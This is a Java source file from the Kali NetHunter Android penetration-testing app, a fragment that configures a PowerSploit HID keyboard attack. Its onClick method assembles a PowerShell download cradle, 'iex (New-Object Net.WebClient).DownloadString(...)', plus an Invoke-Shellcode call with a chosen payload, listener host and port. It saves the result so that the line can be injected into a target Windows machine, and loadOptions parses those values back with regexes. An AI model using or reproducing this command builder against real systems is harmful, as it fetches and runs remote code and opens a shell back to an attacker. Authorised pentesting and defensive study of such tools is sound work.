package com.offsec.nethunter;

import android.content.Context;
import android.content.SharedPreferences;
import android.os.Bundle;
import android.view.LayoutInflater;
import android.view.View;
import android.view.View.OnClickListener;
import android.view.ViewGroup;
import android.widget.ArrayAdapter;
import android.widget.Button;
import android.widget.EditText;
import android.widget.Spinner;
import android.widget.TextView;

import com.offsec.nethunter.utils.NhPaths;
import com.offsec.nethunter.utils.ShellExecuter;

import java.util.regex.Matcher;
import java.util.regex.Pattern;

import androidx.annotation.Nullable;

public class HidPowerSploitFragment extends HidFragment implements OnClickListener {
    private Context context;
    private String configFilePath;
    private String configFileUrlPath;

    @Override
    public void onCreate(@Nullable Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        context = getContext();
        configFilePath = NhPaths.CHROOT_PATH() + "/var/www/html/powersploit-payload";
        configFileUrlPath = NhPaths.CHROOT_PATH() + "/var/www/html/powersploit-url";
    }

    @Override
    public View onCreateView(LayoutInflater inflater, ViewGroup container,
                             Bundle savedInstanceState) {
        View rootView = inflater.inflate(R.layout.hid_powersploit, container, false);
        TextView powersploitDescription = rootView.findViewById(R.id.hid_powersploit_desc);
        SharedPreferences sharedpreferences = getActivity().getSharedPreferences(BuildConfig.APPLICATION_ID, Context.MODE_PRIVATE);
        boolean iswatch = sharedpreferences.getBoolean("running_on_wearos", false);
        if (iswatch) powersploitDescription.setText("PowerSploit");
        Button b = rootView.findViewById(R.id.powersploitOptionsUpdate);
        b.setOnClickListener(this);
        loadOptions(rootView);
        return rootView;
    }

    public void onClick(View v) {
        if (v.getId() == R.id.powersploitOptionsUpdate) {
            if (getView() == null) {
                return;
            }
            ShellExecuter exe = new ShellExecuter();
            EditText ip = getView().findViewById(R.id.ipaddress);
            EditText port = getView().findViewById(R.id.port);

            Spinner payload = getView().findViewById(R.id.payload);
            String payloadValue = payload.getSelectedItem().toString();

            EditText newPayloadUrl = getView().getRootView().findViewById(R.id.payloadUrl);
            String newString = "Invoke-Shellcode -Payload " + payloadValue + " -Lhost " + ip.getText() + " -Lport " + port.getText() + " -Force";
            String newText = "iex (New-Object Net.WebClient).DownloadString(\"" + newPayloadUrl.getText() + "\"); " + newString;

            boolean isSaved = exe.SaveFileContents(newText, configFileUrlPath);
            if (isSaved) {
                NhPaths.showMessage(context, "Source updated");
            } else {
                NhPaths.showMessage(context, "Source not updated (configFileUrlPath)");
            }
        } else {
            NhPaths.showMessage(context, "Unknown click");
        }
    }

    private void loadOptions(final View rootView) {
        final EditText payloadUrl = rootView.findViewById(R.id.payloadUrl);
        final EditText port = rootView.findViewById(R.id.port);
        final Spinner payload = rootView.findViewById(R.id.payload);
        final ShellExecuter exe = new ShellExecuter();

        new Thread(() -> {
            final String textUrl = exe.ReadFile_SYNC(configFileUrlPath);
            final String text = exe.ReadFile_SYNC(configFilePath);
            String regExPatPayloadUrl = "DownloadString\\(\"(.*)\"\\)";
            Pattern patternPayloadUrl = Pattern.compile(regExPatPayloadUrl, Pattern.MULTILINE);
            final Matcher matcherPayloadUrl = patternPayloadUrl.matcher(textUrl);

            String[] lines = text.split("\n");
            final String line = lines[lines.length - 1];

            String regExPatIp = "-Lhost (.*) -Lport";
            Pattern patternIp = Pattern.compile(regExPatIp, Pattern.MULTILINE);
            final Matcher matcherIp = patternIp.matcher(line);

            String regExPatPort = "-Lport (.*) -Force";
            Pattern patternPort = Pattern.compile(regExPatPort, Pattern.MULTILINE);
            final Matcher matcherPort = patternPort.matcher(line);

            String regExPatPayload = "-Payload (.*) -Lhost";
            Pattern patternPayload = Pattern.compile(regExPatPayload, Pattern.MULTILINE);
            final Matcher matcherPayload = patternPayload.matcher(line);

            payloadUrl.post(() -> {

                if (matcherPayloadUrl.find()) {
                    String payloadUrlValue = matcherPayloadUrl.group(1);
                    payloadUrl.setText(payloadUrlValue);
                }

                if (matcherIp.find()) {
                    String ipValue = matcherIp.group(1);
                    EditText ip = rootView.findViewById(R.id.ipaddress);
                    ip.setText(ipValue);
                }

                if (matcherPort.find()) {
                    String portValue = matcherPort.group(1);
                    port.setText(portValue);
                }

                if (matcherPayload.find()) {
                    String payloadValue = matcherPayload.group(1);
                    @SuppressWarnings("unchecked")
                    ArrayAdapter<String> myAdap = (ArrayAdapter<String>) payload.getAdapter();
                    myAdap.getPosition(payloadValue);
                    int spinnerPosition;
                    spinnerPosition = myAdap.getPosition(payloadValue);
                    payload.setSelection(spinnerPosition);
                }
            });
        }).start();
    }
}
